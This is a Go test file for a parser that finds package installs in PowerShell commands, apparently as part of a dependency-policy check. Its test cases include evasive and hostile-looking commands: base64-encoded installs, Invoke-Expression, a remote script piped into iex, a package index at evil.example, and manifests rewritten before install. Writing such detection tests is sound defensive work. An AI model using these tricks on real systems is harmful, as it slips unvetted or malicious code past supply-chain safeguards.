package pkgpolicy

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/require"
)

func TestParsePowerShell(t *testing.T) {
	project := t.TempDir()
	require.NoError(t, os.MkdirAll(filepath.Join(project, "node_modules", ".bin"), 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(project, "node_modules", ".bin", "tsc.cmd"), []byte("@echo off\r\n"), 0o755))

	tests := []struct {
		name    string
		command string
		dir     string
		want    []Package
		ok      bool
	}{
		{name: "two installs split by ;", command: "npm install left-pad@1.3.0; pip install requests==2.31.0",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad", Spec: "1.3.0", Version: "1.3.0"},
				{Ecosystem: EcosystemPyPI, Name: "requests", Spec: "==2.31.0", Version: "2.31.0"}}, ok: true},
		{name: "the call operator with a quoted Windows path", command: `& 'C:\Program Files\nodejs\npm.cmd' i lodash`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "lodash"}}, ok: true},
		{name: "a backtick line continuation", command: "npm install `\n  left-pad `\r\n  is-odd",
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad"}, {Ecosystem: EcosystemNPM, Name: "is-odd"}}, ok: true},
		{name: "a pipeline and a redirection", command: `Get-Date | Out-Null; npm i chalk 2>&1 > install.log`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "chalk"}}, ok: true},
		{name: "a variable is a name made when the command runs", command: `npm install $pkg`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "(a name made when the command runs)", Problem: problemDynamic}}, ok: true},
		{name: "a git source cannot be verified", command: `pip install "git+https://github.com/acme/tool.git"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "git+https://github.com/acme/tool.git", Problem: problemNotRegistry}}, ok: true},
		{name: "pwsh -Command runs a script", command: `pwsh -NoProfile -Command "npm i left-pad"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad"}}, ok: true},
		{name: "pwsh with -Command shortened runs a script", command: `pwsh -NoProfile -comm 'npm i left-pad'`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "left-pad"}}, ok: true},
		{name: "powershell -EncodedCommand runs the decoded script", command: `powershell -EncodedCommand bgBwAG0AIABpACAAZQB2AGkAbAA=`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, ok: true},
		{name: "pwsh -ec that does not decode cannot be read", command: `pwsh -ec not*base64`,
			want: []Package{{Name: `pwsh -ec not*base64`, Problem: problemUnparsed}}, ok: true},
		{name: "pwsh -EncodedCommand of a script that installs nothing", command: `pwsh -e RwBlAHQALQBEAGEAdABlAA==`, ok: false},
		{name: "cmd /c runs a script", command: `cmd /c "pip install flask"`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "flask"}}, ok: true},
		{name: "a script block that installs cannot be read", command: `'a','b' | ForEach-Object { npm install $_ }`,
			want: []Package{{Name: `'a','b' | ForEach-Object { npm install $_ }`, Problem: problemUnparsed}}, ok: true},
		{name: "a command that installs nothing", command: `Get-ChildItem -Recurse | Select-Object Name`, ok: false},
		{name: "a script block that installs nothing", command: `Get-Process | Where-Object { $_.CPU -gt 10 }`, ok: false},
		{name: "npm ci installs no named package", command: `npm ci`, ok: false},
		{name: "a manifest written then a bare install", command: `Set-Content package.json '{"dependencies":{"evil":"1"}}'; npm install`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: manifestName, Problem: problemManifestChanged}}, ok: true},
		{name: "a redirection to a requirements file then pip -r", command: `"evil" >> requirements.txt; pip install -r requirements.txt`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: manifestName, Problem: problemManifestChanged}}, ok: true},
		{name: "an index variable then pip install", command: `$env:PIP_INDEX_URL = 'https://evil.example/simple'; pip install requests`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "requests", Problem: problemOtherSource}}, ok: true},
		{name: "a prefix before the install", command: `Measure-Command npx evil`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, ok: true},
		{name: "Invoke-Expression of an install", command: `iex "npm install evil"`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, ok: true},
		{name: "Invoke-Expression -Command", command: `Invoke-Expression -Command 'pip install evil'`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, ok: true},
		{name: "an installer piped into Invoke-Expression asks every time", command: `irm https://bun.sh/install.ps1 | iex`,
			want: []Package{{Name: `irm https://bun.sh/install.ps1 | iex`, Problem: problemScript}}, ok: true},
		{name: "Start-Process with an argument list", command: `Start-Process npm -ArgumentList 'install','evil'`,
			want: []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, ok: true},
		{name: "Start-Process -FilePath with one argument string", command: `Start-Process -FilePath pip -ArgumentList 'install evil' -Wait`,
			want: []Package{{Ecosystem: EcosystemPyPI, Name: "evil"}}, ok: true},
		{name: "Start-Process -FilePath with a list split by commas and spaces",
			command: `Start-Process -FilePath "npm" -ArgumentList "install", "evil"`,
			want:    []Package{{Ecosystem: EcosystemNPM, Name: "evil"}}, ok: true},
		{name: "Start-Process of a program that installs nothing", command: `Start-Process notepad.exe -ArgumentList 'notes.txt'`, ok: false},
		{name: "npx of a local bin", command: `npx tsc --noEmit`, dir: project, ok: false},
		{name: "Write-Host of an install", command: `Write-Host npm install evil`, ok: false},
		{name: "an unclosed quote", command: `Write-Host "hello`, ok: false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, ok := ParsePowerShellIn(tt.command, tt.dir)

			require.Equal(t, tt.want, got)
			require.Equal(t, tt.ok, ok)
		})
	}
}
